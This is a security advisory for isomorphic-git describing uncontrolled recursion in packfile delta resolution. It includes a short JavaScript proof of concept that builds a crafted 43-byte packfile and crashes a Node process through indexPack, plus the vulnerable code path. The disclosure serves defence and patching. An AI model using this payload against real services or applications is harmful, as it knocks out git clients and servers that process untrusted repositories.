---
title: Uncontrolled recursion in packfile delta resolution
summary: Cloning, fetching or indexing a tiny crafted packfile sends isomorphic-git into a loop that never ends, so the Node process runs out of memory and crashes.
ghsa: GHSA-gc36-m2g3-8cwj
repo: isomorphic-git/isomorphic-git
severity: medium
cwes: [CWE-674]
ecosystem: npm
packages:
  - { name: isomorphic-git, affected: '<= 1.44.20', patched: 1.44.21 }
fixes:
  - https://github.com/isomorphic-git/isomorphic-git/pull/2537
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: luantaraschi, role: remediation_developer }
  - { login: jcubic, role: remediation_reviewer }
  - { login: jcubic, role: coordinator }
timeline:
  - { date: 2026-10-31, event: reported }
  - { date: 2026-12-02, event: patched }
  - { date: 2026-12-02, event: released, note: 1.44.21 }
  - { date: 2026-12-06, event: triaged }
  - { date: 2026-12-12, event: published }
links:
  - { label: 1.44.21 release notes, url: 'https://github.com/isomorphic-git/isomorphic-git/releases/tag/v1.44.21' }
---

## Summary

isomorphic-git resolves packfile `ofs_delta` objects with no limit on recursion depth and no cycle check, so a crafted packfile can make delta resolution recurse forever. A malicious remote (on `clone`, `fetch`, or `pull`) or a `.pack` passed to `indexPack` triggers it, and the Node process runs out of memory and crashes. Any application that clones, fetches, or indexes an attacker-controlled repository or packfile is denied service.

## Proof of concept

Against the published package (`npm install isomorphic-git@1.44.8`), a 43-byte packfile holding a single self-referential `ofs_delta` crashes the process:

```js
const fs = require('fs')
const zlib = require('zlib')
const git = require('isomorphic-git')

const pack = Buffer.concat([
  Buffer.from('PACK'), Buffer.from([0,0,0,2]), Buffer.from([0,0,0,1]), // header, version 2, 1 object
  Buffer.from([0x61]),            // object header: type 6 (ofs_delta), length 1
  Buffer.from([0x00]),            // delta base offset varint = 0  ->  base = this object
  zlib.deflateSync(Buffer.from([0x00])), // delta payload, inflates to the declared 1 byte
  Buffer.alloc(20),               // trailer (read as the pack sha, never verified)
])
fs.writeFileSync(__dirname + '/malicious.pack', pack)
git.indexPack({ fs, dir: __dirname, gitdir: __dirname, filepath: 'malicious.pack' })
```

The call never returns; in under 30 seconds the process aborts with `FATAL ERROR: Ineffective mark-compacts near heap limit - JavaScript heap out of memory`. The same path runs for a packfile received from a remote during `clone`, `fetch` or `pull`.

## Details

`readSlice` in `GitPackIndex.js` handles an `ofs_delta` by decoding a variable-length offset and recursing into its base:

```js
if (type === 'ofs_delta') {
  const offset = decodeVarInt(reader)
  const baseOffset = start - offset
  ;({ object: base, type } = await this.readSlice({ start: baseOffset }))
}
```

`decodeVarInt` returns 0 for a single `0x00` byte, so `baseOffset === start` and `readSlice` re-enters at the same offset. Nothing stops it: `readDepth` is incremented but never checked against a bound, and the `offsetCache` entry for an offset is written only after its call returns, so a cycle that never returns is never cached. The recursion sits before the inflate step, so each level does almost no work and just accumulates. Canonical git caps delta chains at 50; there's no equivalent limit here, so a long non-cyclic delta chain recurses as deep as the pack says, too.

## Impact

A denial of service against any consumer that processes an untrusted packfile: a hosted or CI git client that clones user-supplied repository URLs, a browser tool that fetches from an arbitrary remote, or anything that calls `indexPack` on an uploaded pack. One small packfile aborts the Node process.

## Patches

Fixed in 1.44.21. An `ofs_delta` whose base doesn't come earlier in the pack is now refused, which is the same check that native git makes, and so is a delta chain that loops back to an object it has already been through.
